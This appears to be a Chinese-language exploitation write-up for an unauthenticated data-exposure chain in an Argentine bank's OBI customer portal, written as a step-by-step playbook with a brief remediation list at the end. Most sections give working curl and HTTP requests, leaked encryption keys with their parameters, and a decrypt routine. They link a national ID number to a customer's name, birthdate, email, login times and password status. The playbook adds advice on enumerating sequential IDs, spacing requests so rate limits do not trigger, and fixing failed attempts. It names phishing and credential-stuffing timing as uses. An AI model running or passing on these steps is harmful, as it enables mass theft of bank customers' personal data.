# OBI 客户门户 /obi/usuarios 零鉴权身份解析链（DNI ↔ id_persona ↔ 邮箱/全档案）

> 家族关系（同一 OBI 门户，均可匿名）：
> - `obi-personas-filtro-unauth-dni-existence-oracle`：filtro 的 409/200 注册状态二分（本条的补充视角）
> - `obi-bundle-hardcoded-test-jwt-unauth-perfilv2-pii`：bundle 内硬编码测试 JWT + perfilV2 PII
> - `obi-bff-softtoken-habilitado-unauth-mfa-state-oracle`：validacion-existencia / softToken 状态侦察
> - `biometria-enrolamiento-unauth-idpersona-envelope-oracle`：生物识别按 id_persona 读状态
> - `obi-bff-envelope-public-keys-offline-decrypt-forge`：信封密钥匿名泄露 → 请求伪造/响应解密
> - 本条补的是**三接口串成的一条完整双向身份解析链**：输入公开 DNI，输出真实姓名/生日/邮箱/登录时间/账号状态；反过来给 id_persona 也能回 DNI。

## 1. 前置条件

- 目标为 OBI 系客户门户：SPA 部署在 `/obi/<module>/`，后端 API 同前缀形如 `/obi/usuarios/api/...`；
- 公网可达，无需任何账号、Cookie、Authorization、API Key；
- 起点可以是 8 位阿根廷 DNI，也可以是一个 8 位 `id_persona`（内部客户号，连号可枚举）；
- 本机有代理时务必 `curl --noproxy '*'`（或 requests `trust_env=False`），否则代理页会污染判据；
- 信封相关接口需要 `requests` + `cryptography`（RSA-OAEP-SHA256 / AES-128-CBC）。

## 2. 密钥材料：匿名可读的 settings.json

```bash
curl -sS --noproxy '*' \
  "https://<OBI_HOST>/obi/usuarios/assets/environment-specific-settings/settings.json"
```

返回 200 + JSON：

| 字段 | 用途 |
|---|---|
| `publicKey` | RSA 公钥（SPKI，base64 DER），用于构造请求信封 |
| `aesKey` | 16 字节响应解密密钥（AES-128-CBC，**IV = key**） |

这一步本身即问题：前端静态配置把「怎么加密请求、怎么解密响应」完整交给匿名访问者。

## 3. 路径 A：DNI → id_persona + 姓名/生日/性别（filtro）

```bash
HOST="<OBI_HOST>"

curl -sS --noproxy '*' -i \
  "https://$HOST/obi/usuarios/api/personas/filtro?numero_documento=<DNI>"
```

命中响应（HTTP 200，application/json；PII 已脱敏）：

```json
{
  "id": "<id_persona>",
  "pais_documento": 80,
  "tipo_documento": 4,
  "numero_documento": "<DNI>",
  "email": null,
  "telefono": null,
  "tipo_persona": "F",
  "nombre": "<NOMBRE>",
  "apellido": "<APELLIDO>",
  "genero": "M",
  "fecha_nacimiento": "YYYY-MM-DDTHH:MM:SS",
  "conflicto": false
}
```

同一端点对「已经是注册客户」的 DNI 返回另一种结果，可作注册状态 oracle：

```
HTTP/1.1 409 Conflict
{"estado":"Conflict","codigo":409,
 "errores":[{"origen":"PersonaController",
             "detalle":"El documento indicado ya se encuentra registrado."}]}
```

参数名负控（确认端点与控制器）：

```
GET /obi/usuarios/api/personas/filtro
HTTP/1.1 400  "'numero_documento' no puede ser null."
```

## 4. 路径 B：POST validacion-existencia（RSA 信封）DNI → id_persona

固定头（`X-Usuario` 值不被校验，任填）：

```
Content-Type: application/json
X-Canal: obi
X-Aplicacion: fe-usuarios
X-Usuario: fe-usuarios
```

请求体：`{"data": base64( RSA-OAEP-SHA256(publicKey, '{"numero_documento":"<DNI>"}') )}`

```http
POST /obi/usuarios/api/usuarios/validacion-existencia HTTP/1.1
Host: <OBI_HOST>
Content-Type: application/json
X-Canal: obi
X-Aplicacion: fe-usuarios
X-Usuario: fe-usuarios

{"data":"<base64(RSA-OAEP-SHA256(publicKey, '{"numero_documento":"<DNI>"}'))>"}
```

```
HTTP/1.1 200 OK
{"data":"<AES-128-CBC 信封>"}
```

用 `aesKey`（16B，IV = key，PKCS7）解密：

```json
{
  "id_persona": 13000000,
  "nro_documento": "<DNI>",
  "fecha_nacimiento": "YYYY-MM-DDT00:00:00",
  "migrado": true,
  "id_estado_usuario": 3
}
```

不存在 DNI → `404 {"estado":"NotFound",...,"detalle":"Persona inexistente."}`，构成稳定存在性 oracle。

### 4.1 反向：id_persona → DNI / 生日 / 账号状态

```bash
curl -sS --noproxy '*' -i \
  -H "X-Canal: obi" -H "X-Aplicacion: fe-usuarios" -H "X-Usuario: fe-usuarios" \
  "https://$HOST/obi/usuarios/api/usuarios/validacion-existencia/<id_persona>"
```

```json
{
  "id_persona": 13000000,
  "nro_documento": "<DNI>",
  "fecha_nacimiento": "YYYY-MM-DD",
  "migrado": true,
  "id_estado_usuario": 8
}
```

要点：不需要 id_persona 对应的任何凭据；连号即可探测账号是否存在、状态如何、口令是否过期，并与正向接口互校（DNI↔id_persona 双向闭链）。

## 5. 路径 C：id_persona → 客户全档案（perfilV2）

```bash
curl -sS --noproxy '*' -i \
  -H "X-Canal: obi" -H "X-Aplicacion: fe-usuarios" -H "X-Usuario: fe-usuarios" \
  "https://$HOST/obi/usuarios/api/usuarios/perfilV2?id_persona=<id_persona>"
```

```json
{
  "id_persona": 13000000,
  "id_usuario": 977000,
  "numero_documento": "<DNI>",
  "tipo_documento": 4,
  "pais": 80,
  "email": "<REDACTED>",
  "nombre": "<NOMBRE>",
  "apellido": "<APELLIDO>",
  "genero": "F",
  "ultimo_login": "YYYY-MM-DDTHH:MM:SS.xx",
  "fecha_vencimiento_clave": "YYYY-MM-DDTHH:MM:SS.xxx",
  "clave_expirada": false
}
```

不存在 id → `404 {"estado":"NotFound","errores":[{"origen":"UsuarioController","detalle":"Perfil inexistente."}]}`。

至此链路闭合：**公开 DNI → 内部客户号 → 真实姓名/生日 → 邮箱 / id_usuario / 上次登录 / 口令到期时间**，全程零认证；反向亦可由 id_persona 回查 DNI。

## 6. 判据速查

| 观察 | 判定 |
|---|---|
| filtro 200 + `id` 非 0 + nombre/apellido/fecha_nacimiento | 未授权读到该 DNI 的身份数据 |
| filtro 409 + `PersonaController` + `ya se encuentra registrado` | 该 DNI 已是本行注册客户（信息同样有效） |
| filtro 400 `'numero_documento' no puede ser null.` | 端点存在、参数名正确 |
| POST validacion-existencia 200 + 解密出 `id_persona` | 未授权 DNI→内部客户号 |
| GET validacion-existencia/{id} 200 + `nro_documento` | 未授权 id_persona→DNI（反向 oracle） |
| validacion-existencia 404 `Persona inexistente` | 该 DNI 不存在（不是失败） |
| perfilV2 200 + email/id_usuario/ultimo_login | 未授权读到客户完整档案 |
| perfilV2 404 `Perfil inexistente` | 该 id_persona 不存在（不是失败） |
| 三接口返回的 `numero_documento` 相互一致 | 链路成立，排除缓存/串号 |
| HTML / SPA 首页 / 502 / 503 | 前缀写错或 WAF/代理介入，不能判否 |

## 7. 批量枚举实测

- 对 `id_persona` 连号 13000011..13000020 采样 10 个：**200 命中 4 个**，其余 404 `Perfil inexistente`，命中率 4/10 —— 说明连号空间里真实客户密度高，且响应随记录存在性二分，排除固定回显；
- 纯只读、无副作用；先 1 个已知存在样本 + 1 个明显不存在样本做正负对照；
- 按 DNI 连号或 id_persona 连号均可，间隔 ≥3s（实测 ≥3.2s 无 429），遇 429/403 退避；
- 先小样本（十位数）确认响应稳定与去重口径，再按授权范围放量；
- 输出只保留必要字段（id_persona / 命中标志），PII 不落明文。

## 8. 串联：生物识别 / RENAPER 状态

同一 BFF 的 `POST /obi/usuarios/api/biometria/enrolamiento` 接受 `{"data": base64(RSA-OAEP-SHA256(publicKey, "<id_persona>"))}`，200 解密后返回：

```json
{"estado_enrolamiento":"CONFIRMED",
 "identificacion_digital":{"porcentaje_similitud_renaper":98.0,"id_tramite":1560000},
 "last_ok_validation_date":"..."}
```

不存在 id → 404 `BiometriaController`。由此形成「DNI → 身份 → 生物识别/KYC 状态」完整链，详见 `biometria-enrolamiento-unauth-idpersona-envelope-oracle`。

## 9. 失败常见原因

| 现象 | 原因 |
|---|---|
| 200 但 body 是 HTML/SPA 首页 | 走了本机代理或路由回落；加 `--noproxy '*'`，检查响应 Content-Type |
| 全量 DNI/id 都 200 且同样内容 | 被 CDN/WAF 统一改写，先做阳性对照 |
| filtro 404 | `/obi/usuarios/` 前缀不对，或该门户不是 OBI 系 |
| POST validacion-existencia 400 `data ... invalid` | body 没用 `{"data": base64(...)}` 包一层，或用了 PKCS1 而非 OAEP-SHA256 |
| RSA 加密报长度错 | publicKey 没做 base64 DER 解析，或取成了前端另一把 key |
| 200 但解密出乱码 | AES 参数错：应 128 位、CBC、**IV = key**、PKCS7（不是 GCM、不是零 IV） |
| GET validacion-existencia 404 但 filtro 正常 | 路径结尾的 id_persona 为空/非数字；必须是数字路径段 |
| perfilV2 400/500 | id_persona 不是纯数字，或混入了额外参数 |
| 返回字段与请求 id 不一致 | 命中缓存或串号，复核响应里的 `id_persona` |

## 10. 影响与边界

- 影响为**未授权个人信息读取（高）**：可把公开 DNI 批量关联到真实姓名、生日、邮箱、登录用户名、上次登录与账号/口令状态；反向亦可由 id_persona 回查 DNI；
- 不返回明文口令或密码哈希，不能直接登录；价值在社工画像、定向钓鱼、撞库时间窗判断，以及按 id_persona 扩展其它接口（biometria / referidos / claves）；
- 阿根廷 DNI 为 8 位数字，空间有限，配合 id_persona 连号枚举即可规模化；
- 本例仅做小样本只读验证，未做全量拖库。

## 11. 修复建议

1. 三个接口全部接入用户态鉴权，禁止匿名访问；
2. 服务端校验请求的 id_persona/DNI 与当前会话主体一致，禁止客户端任意指定；
3. filtro 的 409/200 差异对外统一话术，避免成为注册状态 oracle；
4. `settings.json` 不要把响应解密密钥下发到匿名可读的静态资源（信封不构成安全边界）；
5. 对 DNI/id_persona 维度的查询做限速、审计与枚举告警。